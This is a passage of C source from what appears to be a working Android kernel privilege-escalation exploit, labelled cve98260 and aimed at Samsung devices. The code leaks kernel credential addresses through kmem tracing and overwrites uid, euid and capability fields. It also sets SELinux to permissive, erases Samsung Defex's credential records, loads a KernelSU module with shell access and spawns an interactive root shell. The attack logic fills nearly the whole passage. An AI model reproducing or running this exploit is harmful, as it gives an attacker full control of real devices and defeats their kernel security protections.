        else if (!strncmp(line, "TracerPid:", 10))
            (void)sscanf(line + 10, " %15s", tracer);
        else if (!strncmp(line, "Threads:", 8))
            (void)sscanf(line + 8, " %d", &threads);
    }
    fclose(f);
    logf("[diag] %s: state=%s sigpnd=%s shdpnd=%s tracer=%s threads=%d\n",
         tag, state, sigpnd, shdpnd, tracer, threads);
}

/* Echo the child's fsynced breadcrumbs into the main log before we park. */
static void dump_child_log(void)
{
    const char *ko = getenv("CVE_KSU_PATCHED");
    char path[256], line[512], *slash;
    FILE *f;

    if (!ko || !*ko || strlen(ko) >= sizeof(path) - 12)
        return;
    strcpy(path, ko);
    slash = strrchr(path, '/');
    if (!slash)
        return;
    strcpy(slash + 1, "child.log");
    f = fopen(path, "r");
    if (!f)
        return;
    logf("[child-log] %s\n", path);
    while (fgets(line, sizeof(line), f)) {
        size_t n = strlen(line);

        while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
            line[--n] = 0;
        if (n)
            logf("[child] %s\n", line);
    }
    fclose(f);
}

static int evict_stall(struct evict *ev)
{
    char c = 'x';
    int stt = 0;
    long t0;

    trace_start();
    if (write(ev->tgo_w, &c, 1) != 1) {
        logf("[-] evict: exec go failed errno=%d\n", errno);
        trace_stop();
        return -1;
    }
    close(ev->tgo_w);
    ev->tgo_w = -1;
    t0 = now_ms();
    for (;;) {
        pid_t w = waitpid(ev->pid, &stt, WNOHANG);

        if (w == ev->pid)
            break;
        if (w < 0 && errno != EINTR) {
            logf("[-] evict: waitpid errno=%d\n", errno);
            trace_stop();
            return -1;
        }
        if (now_ms() - t0 > 8000) {
            logf("[-] evict: leader did not reach exit stop\n");
            trace_stop();
            return -1;
        }
        usleep(1000);
    }
    if (!WIFSTOPPED(stt) || WSTOPSIG(stt) != SIGTRAP ||
        ((stt >> 16) & 0xff) != PTRACE_EVENT_EXIT) {
        logf("[-] evict: leader status=%#x (no exit stop)\n", stt);
        trace_stop();
        return -1;
    }
    {
        unsigned long msg = 0;

        (void)ptrace(PTRACE_GETEVENTMSG, ev->pid, 0, &msg);
        logf("[+] evict: leader held at PTRACE_EVENT_EXIT st=%#x "
             "exitcode=%#lx\n", stt, msg);
    }
    dump_task_state(ev->pid, ev->etid, "held");
    return 0;
}

static unsigned long long evict_leak(struct evict *ev, unsigned char *raw,
                                     struct ev *evs)
{
    long n = read_cpu(g_cpu, raw, 48u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    unsigned long long R = 0, site = 0;
    int nr = 0, nsame = 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != ev->etid ||
            evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
            continue;
        nr++;
        if (g_cred_site && evs[i].site != g_cred_site)
            continue;
        nsame++;
        if (!R) {
            R = evs[i].ptr;
            site = evs[i].site;
        }
    }
    trace_stop();
    logf("[evict] cred alloc matches=%d site_hits=%d R=%#llx site=%#llx "
         "recs=%d\n", nr, nsame, R, site, c);
    return R;
}

static int evict_release(struct evict *ev)
{
    if (ev->attached) {
        if (ptrace(PTRACE_DETACH, ev->pid, 0, 0) < 0) {
            logf("[-] evict: detach failed errno=%d\n", errno);
            return -1;
        }
        ev->attached = 0;
    }
    return 0;
}

static unsigned long long calibrate_cred_site(unsigned char *raw,
                                              struct ev *evs)
{
    unsigned long long cand[32] = {0};
    int hits[32] = {0}, nc = 0, c, made = 0;
    int me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 8; i++)
        if (syscall(SYS_setuid, syscall(SYS_getuid)) == 0)
            made++;
    usleep(2000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;
    for (int i = 0; i < c; i++) {
        int k, f = 0;

        if (evs[i].type != EV_KMEM_CACHE_ALLOC || evs[i].pid != me ||
            evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
            continue;
        for (k = 0; k < nc; k++)
            if (cand[k] == evs[i].site) { hits[k]++; f = 1; break; }
        if (!f && nc < 32) { cand[nc] = evs[i].site; hits[nc] = 1; nc++; }
    }
    {
        int best = -1;

        for (int k = 0; k < nc; k++)
            if (best < 0 || hits[k] > hits[best])
                best = k;
        if (best >= 0 && hits[best] >= 2) {
            g_cred_site = cand[best];
            logf("[cred-site] live=%#llx hits=%d made=%d recs=%d\n",
                 g_cred_site, hits[best], made, c);
            return g_cred_site;
        }
    }
    logf("[cred-site] calibration failed made=%d sites=%d recs=%d\n",
         made, nc, c);
    return 0;
}

static int evict_plant_target(unsigned long long target, int kind, int tag,
                              unsigned char *raw, struct ev *evs,
                              const char *what, int tries)
{
    for (int p = 0; p < tries; p++) {
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        logf("[+] evict plant %s %d/%d target=%#llx\n", what, p + 1, tries,
             target);
        run_plant(target, kind, tag, &r, raw, evs);
        if (r.ok)
            return 0;
    }
    return -1;
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw, struct ev *evs,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go[2], st[2];
        pid_t p;
        long n;
        int c, hello = 0;
        unsigned long long R = 0, site = 0;
        int cred_matches = 0;

        if (pipe(go) || pipe(st))
            return 0;
        p = fork();
        if (p == 0) {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                                     (char *)(shell_mode ? "shell" : "verify"), NULL };

                execve("/proc/self/exe", av, (char *const *)cve_child_env());
            }
            _exit(127);
        }
        if (p < 0) {
            close(go[0]); close(go[1]); close(st[0]); close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        trace_start();
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        for (int i = 0; i < c; i++) {
            if (evs[i].type == EV_KMEM_CACHE_ALLOC && evs[i].pid == (int)p &&
                evs[i].req == CRED_REQ && evs[i].alloc == CRED_ALLOC &&
                (evs[i].site & 0x1fffff) == CRED_SITE_LOW21) {
                /*
                 * exec can allocate more than one cred (for example an
                 * intermediate cred replaced by the LSM/exec cred).  The
                 * committed object is the last allocation for this pid.
                 */
                R = evs[i].ptr;
                site = evs[i].site;
                cred_matches++;
            }
        }
        if (R) {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                       "recs=%d matches=%d\n",
                       attempt, p, R, site & 0x1fffff, c, cred_matches);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
               "matches=%d failed\n",
               attempt, p, R, hello, c, cred_matches);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static unsigned long long read_pid_status_hex(pid_t pid, const char *key);

static int wait_child_main(int shell_mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    {
        const char *ksu = getenv("CVE_KSU_MODE");

        if (ksu && !strcmp(ksu, "1")) {
            const char *ko = getenv("CVE_KSU_PATCHED");
            const char *fd_env = getenv("CVE_KSU_FD");
            const char *mf_env = getenv("CVE_KSU_MEMFD");
            struct stat stb;
            void *mbuf = NULL;
            unsigned long long msize = 0;
            int mfd = -1;
            int fd = -1, fe = 0, pe = 0, ine = 0;
            long rc = -1;
            long sf_ret, sfg_ret;
            int sf_errno, sfg_errno;

            memset(&rep, 0, sizeof(rep));
            rep.magic = CHILD_MAGIC;
            rep.ksu_ret = -1;
            rep.ko_fd = -1;
            rep.ko_memfd = -1;
            rep.stage = CHILD_STAGE_NONE;
            rep.uid = (int)syscall(SYS_getuid);
            rep.euid = (int)syscall(SYS_geteuid);
            rep.cap_effective = read_pid_status_hex(getpid(), "CapEff");
            logf("[child] post-exec uid=%d euid=%d CapEff=%#llx\n",
                   rep.uid, rep.euid, rep.cap_effective);

            /*
             * Map the module image the parent copied into a memfd.  It was
             * created before the victim fork, so it carries the pre-plant
             * creds and can be loaded with init_module() if finit_module()
             * is denied.
             */
            if (mf_env && *mf_env) {
                int x = atoi(mf_env);

                if (x >= 0) {
                    errno = 0;
                    if (fstat(x, &stb) == 0 && S_ISREG(stb.st_mode) &&
                        stb.st_size > 0) {
                        void *p = mmap(NULL, (size_t)stb.st_size, PROT_READ,
                                       MAP_PRIVATE, x, 0);

                        if (p != MAP_FAILED) {
                            mbuf = p;
                            msize = (unsigned long long)stb.st_size;
                            mfd = x;
                        } else {
                            logf("[child] memfd=%d mmap errno=%d\n",
                                   x, errno);
                        }
                    } else {
                        logf("[child] memfd=%d fstat errno=%d\n", x, errno);
                    }
                }
            }
            rep.ko_memfd = mfd;
            rep.ko_memfd_size = msize;

            /*
             * Prefer the descriptor opened by the exec thread before
             * execve(); it carries the pre-plant shell creds and avoids a
             * post-plant open() that Defex can reject.  Fall back to a
             * local open for the non-evict path.
             */
            if (fd_env && *fd_env) {
                int x = atoi(fd_env);

                if (x >= 0) {
                    errno = 0;
                    if (fstat(x, &stb) == 0 && S_ISREG(stb.st_mode)) {
                        char probe[16];

                        fd = x;
                        rep.stage = CHILD_STAGE_FD;
                        rep.ko_size = (unsigned long long)stb.st_size;
                        rep.ko_mode = (int)stb.st_mode;
                        errno = 0;
                        if (pread(fd, probe, sizeof(probe), 0) < 0) {
                            pe = errno;
                            rep.probe_errno = pe;
                            logf("[child] inherited fd=%d pread errno=%d\n",
                                   fd, pe);
                        }
                    } else {
                        ine = errno;
                        logf("[child] inherited fd=%d fstat errno=%d\n",
                               x, ine);
                        if (x > 4)
                            close(x);
                    }
                }
            }
            if (fd < 0) {
                rep.open_errno = ine;
                if (!ko || !*ko) {
                    rep.ksu_ret = -2;
                    logf("[-] child: CVE_KSU_PATCHED missing\n");
                } else {
                    errno = 0;
                    fd = open(ko, O_RDONLY | O_CLOEXEC);
                    if (fd < 0) {
                        fe = errno;
                        rep.open_errno = fe;
                        logf("[-] child: open %s failed errno=%d\n", ko, fe);
                    } else {
                        rep.stage = CHILD_STAGE_OPEN;
                    }
                }
            }

            if (fd >= 0 || mbuf) {
                if (fd >= 0) {
                    if (fstat(fd, &stb) == 0) {
                        rep.ko_size = (unsigned long long)stb.st_size;
                        rep.ko_mode = (int)stb.st_mode;
                    }
                    rep.ko_fd = fd;
                }

                /*
                 * P1-5: the parent plants uid/gid=0 only.  The child sets
                 * the filesystem ids from those planted values.  This is
                 * accepted because the new fsuid/fsgid equal old uid/gid
                 * (already 0), and cap_task_fix_setuid's setfsuid mask
                 * preserves CAP_SYS_MODULE (bit 16).
                 */
                errno = 0;
                sf_ret = syscall(SYS_setfsuid, 0);
                sf_errno = errno;
                errno = 0;
                sfg_ret = syscall(SYS_setfsgid, 0);
                sfg_errno = errno;
                {
                    /* setfsuid(-1) returns the fsuid without changing it. */
                    int cur_fsuid = (int)syscall(SYS_setfsuid, -1);
                    int cur_fsgid = (int)syscall(SYS_setfsgid, -1);

                    logf("[child] setfsuid/setfsgid 0: prev=%ld/%ld "
                           "errno=%d/%d fsuid=%d fsgid=%d uid=%d euid=%d\n",
                           sf_ret, sfg_ret, sf_errno, sfg_errno,
                           cur_fsuid, cur_fsgid,
                           (int)syscall(SYS_getuid),
                           (int)syscall(SYS_geteuid));
                }
                rep.uid = (int)syscall(SYS_getuid);
                rep.euid = (int)syscall(SYS_geteuid);
                rep.cap_effective = read_pid_status_hex(getpid(), "CapEff");
                logf("[child] pre-finit uid=%d euid=%d CapEff=%#llx\n",
                       rep.uid, rep.euid, rep.cap_effective);
            }

            if (fd >= 0) {
                rep.stage = CHILD_STAGE_FINIT;
                errno = 0;
                rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
                fe = errno;
                rep.ksu_ret = (int)rc;
                rep.ksu_errno = fe;
                logf("[child] finit_module(fd=%d %s)=%ld errno=%d uid=%d "
                       "euid=%d\n", fd, ko ? ko : "?", rc, fe, rep.uid,
                       rep.euid);
            }
            if (mbuf && rep.ksu_ret != 0) {
                long irc;

                rep.stage = CHILD_STAGE_INIT;
                errno = 0;
                irc = syscall(SYS_init_module, mbuf, (unsigned long)msize,
                              "allow_shell=1");
                rep.init_ret = (int)irc;
                rep.init_errno = errno;
                logf("[child] init_module(memfd=%d size=%llu)=%ld errno=%d\n",
                       mfd, msize, irc, rep.init_errno);
                if (irc == 0) {
                    rep.ksu_ret = 0;
                    rep.ksu_errno = 0;
                }
            }
            if (fd >= 0)
                close(fd);
            if (mbuf)
                munmap(mbuf, (size_t)msize);
            (void)write(4, &rep, sizeof(rep));
            close(4);
            _exit(rep.ksu_ret == 0 ? 0 : 2);
        }
    }

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0) {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
           rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0) {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        if (shell_mode) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };

            execve("/system/bin/sh", av, (char *const *)cve_child_env());
        } else {
            char *const av[] = { (char *)"sh", (char *)"-c",
                (char *)"id; cat /proc/self/attr/current; "
                        "if [ -n \"$CVE_ROOT_SCRIPT\" ] && [ -f \"$CVE_ROOT_SCRIPT\" ]; "
                        "then sh \"$CVE_ROOT_SCRIPT\"; echo ROOT_SCRIPT_RC=$?; fi; "
                        "echo ROOT_SHELL_OK", NULL };

            execve("/system/bin/sh", av, (char *const *)cve_child_env());
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

static int read_text_file(const char *path, char *out, size_t cap)
{
    int fd, n;

    if (!cap)
        return -EINVAL;
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -errno;
    n = read(fd, out, cap - 1);
    close(fd);
    if (n < 0)
        return -errno;
    out[n] = 0;
    return n;
}

static int read_int_file(const char *path)
{
    char buf[64];
    int n = read_text_file(path, buf, sizeof(buf));

    if (n < 0)
        return n;
    return atoi(buf);
}

static unsigned long long read_pid_status_hex(pid_t pid, const char *key)
{
    char line[256];
    char prefix[32];
    char path[64];
    unsigned long long value = 0;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    f = fopen(path, "r");
    if (!f)
        return 0;
    snprintf(prefix, sizeof(prefix), "%s:", key);
    while (fgets(line, sizeof(line), f))
        if (!strncmp(line, prefix, strlen(prefix)) &&
            sscanf(line + strlen(prefix), "%llx", &value) == 1)
            break;
    fclose(f);
    return value;
}

static int cve98260_wait(int shell_mode)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    return wait_child_main(shell_mode);
}

static int ksu_grant_root(void)
{
    int fd = -1;
    long rc, g;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    logf("[ksu] grant fd: rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    if (fd < 0)
        return -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    logf("[ksu] GRANT_ROOT rc=%ld errno=%d uid=%d euid=%d\n",
           g, errno, getuid(), geteuid());
    close(fd);
    return (int)g;
}

/* /proc/modules has a live kernelsu module (not just a stale entry). */
static int ksu_module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

/*
 * Run a command through the existing KernelSU su channel.  Exec
 * /system/bin/su directly rather than through PATH: on a boot where the bind
 * view is absent but /data/adb/ksud exists, the KernelSU execve hook can
 * still redirect the path; a PATH lookup would fail before execve.
 *
 * Returns 0 when the child exits 0; the caller checks the output for the
 * ksu SELinux domain where that matters.  A missing /data/adb/ksud, an
 * unallowlisted shell, or a module loaded without allow_shell=1 all return
 * -1, which selects the GRANT_ROOT bootstrap path.
 */
static int ksu_su_cmd(const char *cmd, char *out, size_t outsz)
{
    int pfd[2];
    pid_t p;
    size_t used = 0;
    int st = 0;
    int timed_out = 0;
    struct pollfd pf;

    if (outsz)
        out[0] = 0;
    if (pipe(pfd) < 0)
        return -1;
    p = fork();
    if (p < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0) {
        char *const av[] = {
            (char *)"su", (char *)"-c", (char *)cmd, NULL
        };

        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[0]);
        close(pfd[1]);
        execve("/system/bin/su", av, (char *const *)cve_child_env());
        _exit(127);
    }
    close(pfd[1]);
    pf.fd = pfd[0];
    pf.events = POLLIN;
    pf.revents = 0;
    if (poll(&pf, 1, 5000) <= 0) {
        timed_out = 1;
    } else {
        ssize_t n;

        while ((n = read(pfd[0], out + used,
                         outsz > used + 1 ? outsz - used - 1 : 0)) > 0) {
            used += (size_t)n;
            if (!outsz || used + 1 >= outsz)
                break;
        }
    }
    close(pfd[0]);
    if (timed_out)
        kill(p, SIGKILL);
    waitpid(p, &st, 0);
    if (outsz)
        out[used < outsz ? used : outsz - 1] = 0;
    if (timed_out)
        return -1;
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0)
        return -1;
    g_root_ok = 1;
    return 0;
}

/* root_stage normally restores enforcing; do it through the working su. */
static void ksu_restore_enforcing(void)
{
    char out[128];

    if (ksu_su_cmd("echo 1 > /sys/fs/selinux/enforce", out,
                   sizeof(out)) == 0)
        logf("[ksu] selinux enforcing restored via su\n");
    else
        logf("[!] selinux enforcing restore failed: %s\n", out);
}

/*
 * Run root_stage from a fresh child.  The parent must stay alive: it still
 * owns any failed-plant zombies, and a shell that inherit them may reap them
 * and panic the kernel.  waitpid() targets only the script child.
 */
static int ksu_run_stage(void)
{
    const char *script = getenv("CVE_ROOT_SCRIPT");
    pid_t p;
    int st = 0;

    if (!script || !*script)
        return -1;
    p = fork();
    if (p == 0) {
        char *const av[] = { (char *)"sh", (char *)script, NULL };

        execve("/system/bin/sh", av, (char *const *)cve_child_env());
        _exit(127);
    }
    if (p < 0 || waitpid(p, &st, 0) != p)
        return -1;
    return st;
}

static int cve98260_worker_main(int argc, char **argv)
{
    unsigned char *raw;
    struct ev *evs;
    int shell_mode = 0, leak_only = 0;
    const char *ksu_mode;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && (!strcmp(argv[1], "ksugrant") || !strcmp(argv[1], "shell"))) {
        logf("[-] RMGU build disables OneSU shell/grant modes\n");
        return 2;
    }
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;

    raw = malloc(48u << 20);
    evs = malloc(sizeof(*evs) * 400000);
    if (!raw || !evs) return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu")) g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        int pc = vuln_precheck("app", argc, argv, 1, 0);
        if (pc == CVE98260_PRECHECK_EXIT_OK)
            return 0;
        if (pc != 0)
            return 2;
    }
    if (!cve98260_active_profile) {
        logf("[-] no matching kernel profile\n");
        return 2;
    }

    pin(g_cpu);
    if (cve98260_trace_ids_init(g_cpu, leak_only, 0) != 0) {
        logf("[-] trace event id probe failed\n");
        return 1;
    }
    if (trace_fields_init() != 0)
        return 1;
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    {
        char t[64];
        int n1 = read_text_file("/proc/sys/kernel/modules_disabled", t,
                                sizeof(t));

        if (n1 >= 0) {
            size_t nl = strcspn(t, "\n");

            t[nl] = 0;
            logf("[precheck] modules_disabled=%s\n", t);
        } else {
            logf("[precheck] modules_disabled errno=%d\n", -n1);
        }
        n1 = read_text_file("/proc/sys/kernel/module_sig_enforce", t,
                            sizeof(t));
        if (n1 >= 0) {
            size_t nl = strcspn(t, "\n");

            t[nl] = 0;
            logf("[precheck] module_sig_enforce=%s\n", t);
        }
    }
    enable_events();
    kick_rss();
    usleep(50000);
    if (verify_page_alloc_fields(raw, evs) != 0)
        return 1;

    g_base = calibrate_base(raw, evs);
    if (!g_base) { logf("[-] base calibration failed\n"); return 1; }

    ksu_mode = getenv("CVE_KSU_MODE");
    int a55_ksu = ksu_mode && !strcmp(ksu_mode, "1") &&
                  cve98260_active_profile->kdp_ro_cred;
    int a55_evict = 0;
    int ksu_prepared = 0;
    struct evict ev;

    memset(&ev, 0, sizeof(ev));
    if (a55_ksu)
        calibrate_cred_site(raw, evs);
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = 0;

    if (a55_ksu) {
        /*
         * Create the module image fd before the victim fork so the exec
         * thread inherits it, then patch and load the module before the
         * exec thread is released.  The open in evict_exec_pass_ko() must
         * see the freshly renamed inode; a descriptor opened before
         * ko_patch() would still refer to the previous boot's image.
         */
        g_ko_memfd = ko_memfd_create();
        if (ksu_mode && !strcmp(ksu_mode, "1")) {
            if (ksu_prepare_module() != 0) {
                logf("KSU_CHAIN_FAIL\n");
                return 1;
            }
            ksu_prepared = 1;
        }
        if (evict_start(&ev, shell_mode))
            return 1;
        if (evict_stall(&ev)) {
            evict_abort(&ev);
            return 1;
        }
        R = evict_leak(&ev, raw, evs);
        if (!R) {
            logf("[-] evict: no bprm cred captured\n");
            evict_abort(&ev);
            return 1;
        }
        C = ev.pid;
        go_fd = ev.go_w;
        st_fd = ev.st_r;
        a55_evict = 1;
    } else {
        R = leak_cred(raw, evs, &C, &go_fd, &st_fd, shell_mode);
    }
    if (!R) { logf("[-] cred leak failed\n"); return 1; }
    logf("[+] child=%d cred=%#llx\n", C, R);
    if (leak_only) {
        if (a55_evict) {
            evict_abort(&ev);
        } else {
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
        }
        logf("[+] leak-only run complete\n");
        return 0;
    }
    ensure_pool();
    ensure_raw();

    if (ksu_mode && !strcmp(ksu_mode, "1")) {
        struct plant_res r;
        struct child_report rep;
        ssize_t rn = -1;
        int a;

        memset(&r, 0, sizeof(r));
        memset(&rep, 0, sizeof(rep));
        for (a = 0; a < 6; a++) {
            int enforce;

            logf("[+] selinux plant attempt %d/6\n", a + 1);
            run_plant(0, PLANT_SELINUX, 1, &r, raw, evs);
            if (!r.ok)
                continue;
            enforce = read_int_file("/sys/fs/selinux/enforce");
            if (enforce == 0) {
                logf("[ksu] selinux permissive, slide=%#llx verified\n",
                       g_slide);
                break;
            }
            logf("[!] selinux verify miss enforce=%d plant=%d\n",
                   enforce, a + 1);
        }
        if (a == 6) {
            if (g_held)
                park_forever("no verified selinux plant");
            confirm_victim_reaped();
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }

        if (!ksu_prepared) {
            logf("[-] RMGU bridge was not prepared before evict\n");
            if (g_held)
                park_forever("bridge not prepared; held zombies");
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }

        memset(&r, 0, sizeof(r));
        for (a = 0; a < 6; a++) {
            logf("[+] cap plant attempt %d/6\n", a + 1);
            run_plant(R + CRED_CAP_EFFECTIVE, PLANT_PTR, 2, &r, raw, evs);
            if (r.ok) {
                /*
                 * C is still stalled in de_thread(), so /proc/C/status
                 * reports the old cred.  The write lands in bprm->cred;
                 * verify it from the child's post-exec CapEff report.
                 */
                logf("[ksu] cap plant landed; post-exec CapEff will be "
                       "checked\n");
                break;
            }
        }
        if (a == 6) {
            if (g_held)
                park_forever("no cap plant");
            confirm_victim_reaped();
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }

        /*
         * P1-5: plant uid/gid only.  The child derives fsuid/fsgid with
         * setfsuid(0)/setfsgid(0), eliminating the second cred write.
         */
        memset(&r, 0, sizeof(r));
        for (a = 0; a < 6 && !r.ok; a++) {
            logf("[+] loader uid/gid plant attempt %d/6\n", a + 1);
            run_plant(R + CRED_UID_OFF, PLANT_ZERO, 3, &r, raw, evs);
        }
        if (!r.ok)
            park_forever("no loader uid/gid plant");

        if (a55_evict) {
            /*
             * KDP copies the complete struct cred into cred_jar_ro at
             * commit time, so euid must be zero as well; zeroing uid alone
             * leaves the effective uid at 2000 when setuid() is denied by
             * SELinux policy.
             */
            if (evict_plant_target(R + CRED_EUID_OFF, PLANT_ZERO, 4, raw,
                                   evs, "euid", 6))
                logf("[!] evict: euid/egid plant never landed; "
                     "releasing anyway\n");
            /*
             * Samsung Defex PED records the pre-exec creds (uid 2000) for
             * this tgid in creds_fast_hash[].  Erase the record while the
             * exec thread is still blocked in de_thread(); the check then
             * takes the no-record path and whitelists the new root cred.
             */
            if (cve98260_active_profile->defex_creds_fast_hash &&
                C > 0 && C <= 32768) {
                unsigned long long slot =
                    cve98260_active_profile->defex_creds_fast_hash +
                    g_slide + (unsigned long long)C * 8ULL;

                if (evict_plant_target(slot, PLANT_ZERO, 5, raw, evs,
                                       "defex", 3))
                    logf("[!] evict: defex hash plant never landed "
                         "(pid=%d)\n", C);
                else
                    logf("[+] evict: defex creds_fast_hash[%d] cleared\n",
                         C);
            } else {
                logf("[!] evict: defex slot unavailable (pid=%d base=%#llx)\n",
                     C, cve98260_active_profile->defex_creds_fast_hash);
            }
            logf("[+] evict: releasing child (detach)\n");
            if (evict_release(&ev)) {
                logf("[-] evict: release failed\n");
                if (g_held)
                    park_forever("evict release failed; held zombies");
                logf("KSU_CHAIN_FAIL\n");
                return 1;
            }
            logf("[+] evict: released; waiting for exec hello\n");
            {
                int hello = 0;
                struct pollfd pf = { .fd = st_fd, .events = POLLIN };

                if (poll(&pf, 1, 10000) > 0)
                    (void)read(st_fd, &hello, sizeof(hello));
                if (hello != CHILD_HELLO)
                    logf("[!] evict: no exec hello (got %#x)\n", hello);
                else
                    logf("[+] evict: exec hello\n");
            }
        }

        if (write(go_fd, "A", 1) != 1)
            logf("[!] child wake write failed\n");
        else
            logf("[+] evict: wake sent\n");
        close(go_fd);

        {
            struct pollfd pf = { .fd = st_fd, .events = POLLIN };
            char buf[4096], cbuf[1200];
            size_t got = 0, cn = 0;
            int in_crumb = 0, in_report = 0;
            long t0 = now_ms(), dump_at = t0;

            while (got < sizeof(rep)) {
                ssize_t k;
                int pr;

                if (now_ms() - t0 > 25000)
                    break;
                pr = poll(&pf, 1, 1000);
                if (pr > 0) {
                    k = read(st_fd, buf, sizeof(buf));
                    if (k <= 0)
                        break;
                    /*
                     * The 'R' marker and the binary report usually arrive
                     * in the same read() as the last crumb.  Consume the
                     * buffered bytes after 'R' rather than issuing a second
                     * read() on a pipe whose data was already taken.
                     */
                    for (ssize_t i = 0; i < k && got < sizeof(rep); i++) {
                        unsigned char c = (unsigned char)buf[i];

                        if (in_report) {
                            ((char *)&rep)[got++] = (char)c;
                            continue;
                        }
                        if (in_crumb) {
                            if (c == '\n') {
                                cbuf[cn] = 0;
                                logf("[child-crumb] %s\n", cbuf);
                                in_crumb = 0;
                                cn = 0;
                            } else if (cn + 1 < sizeof(cbuf)) {
                                cbuf[cn++] = (char)c;
                            }
                        } else if (c == '!') {
                            in_crumb = 1;
                            cn = 0;
                        } else if (c == 'R') {
                            in_report = 1;
                        }
                    }
                } else if (pr == 0 && now_ms() - dump_at >= 2000) {
                    dump_task_state(C, C, "report-wait");
                    logf("[ksu] waiting report %zu/%zu after %ldms\n",
                         got, sizeof(rep), now_ms() - t0);
                    dump_at = now_ms();
                    dump_child_log();
                } else if (pr < 0 && errno != EINTR) {
                    logf("[!] ksu: report poll errno=%d\n", errno);
                    break;
                }
            }
            rn = (ssize_t)got;
            close(st_fd);
        }
        logf("[ksu] report read n=%zd of %zu (clock=%ldms)\n", rn,
             sizeof(rep), now_ms());
        dump_child_log();
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
